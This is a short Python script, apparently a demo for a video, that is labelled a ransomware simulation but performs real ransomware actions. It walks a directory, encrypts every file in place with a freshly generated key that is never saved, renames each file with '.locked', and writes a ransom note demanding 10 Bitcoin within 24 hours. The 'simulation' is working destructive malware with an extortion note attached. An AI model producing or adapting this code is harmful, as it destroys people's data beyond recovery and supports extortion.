import os
import time
import sys
from cryptography.fernet import Fernet

# ANSI Colors
RED = "\033[91m"
RESET = "\033[0m"
BOLD = "\033[1m"

def generate_key():
    """Generates an encryption key."""
    return Fernet.generate_key()

def encrypt_file(file_path, key):
    """Encrypts a single file."""
    f = Fernet(key)
    with open(file_path, "rb") as file:
        file_data = file.read()
    
    encrypted_data = f.encrypt(file_data)
    
    with open(file_path, "wb") as file:
        file.write(encrypted_data)
    
    new_path = file_path + ".locked"
    os.rename(file_path, new_path)
    return new_path

def simulate_ransomware(target_dir):
    print(f"{RED}{BOLD}[ATTACKER] Initializing ransomware payload...{RESET}")
    time.sleep(1)
    
    key = generate_key()
    
    if not os.path.exists(target_dir):
        return
    
    files_to_encrypt = []
    for root, dirs, files in os.walk(target_dir):
        for file in files:
            if not file.endswith(".locked") and file != "README_TO_DECRYPT.txt":
                files_to_encrypt.append(os.path.join(root, file))
                
    if not files_to_encrypt:
        print("[ATTACKER] No targets found.")
        return
        
    print(f"{RED}[ATTACKER] Targets identified: {len(files_to_encrypt)} files.{RESET}")
    
    # Visual effect for "encryption progress"
    for i, file_path in enumerate(files_to_encrypt):
        try:
            encrypt_file(file_path, key)
            # Simulated progress bar
            progress = (i + 1) / len(files_to_encrypt)
            bar = "#" * int(20 * progress) + "-" * (20 - int(20 * progress))
            sys.stdout.write(f"\r{RED}[ATTACKER] Encrypting: [{bar}] {int(progress*100)}% - {os.path.basename(file_path)}{RESET}")
            sys.stdout.flush()
            time.sleep(0.5) # Slow down for dramatic effect in video
        except Exception as e:
            print(f"\n[ATTACKER] Error: {e}")
            
    # Leave ransom note
    ransom_note_path = os.path.join(target_dir, "README_TO_DECRYPT.txt")
    with open(ransom_note_path, "w") as f:
        f.write("="*50 + "\n")
        f.write("!!! YOUR FILES HAVE BEEN ENCRYPTED !!!\n")
        f.write("="*50 + "\n\n")
        f.write("All your documents, photos, and databases are now locked with military-grade encryption.\n")
        f.write("To decrypt them, send 10 Bitcoin to: 1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2\n")
        f.write("You have 24 hours before the key is deleted.\n")
        
    print(f"\n\n{RED}{BOLD}[ATTACKER] ATTACK COMPLETE. CHECK README_TO_DECRYPT.txt{RESET}")

if __name__ == "__main__":
    current_dir = os.path.dirname(os.path.abspath(__file__))
    project_root = os.path.dirname(current_dir)
    target_directory = os.path.join(project_root, "important_data")
    
    simulate_ransomware(target_directory)
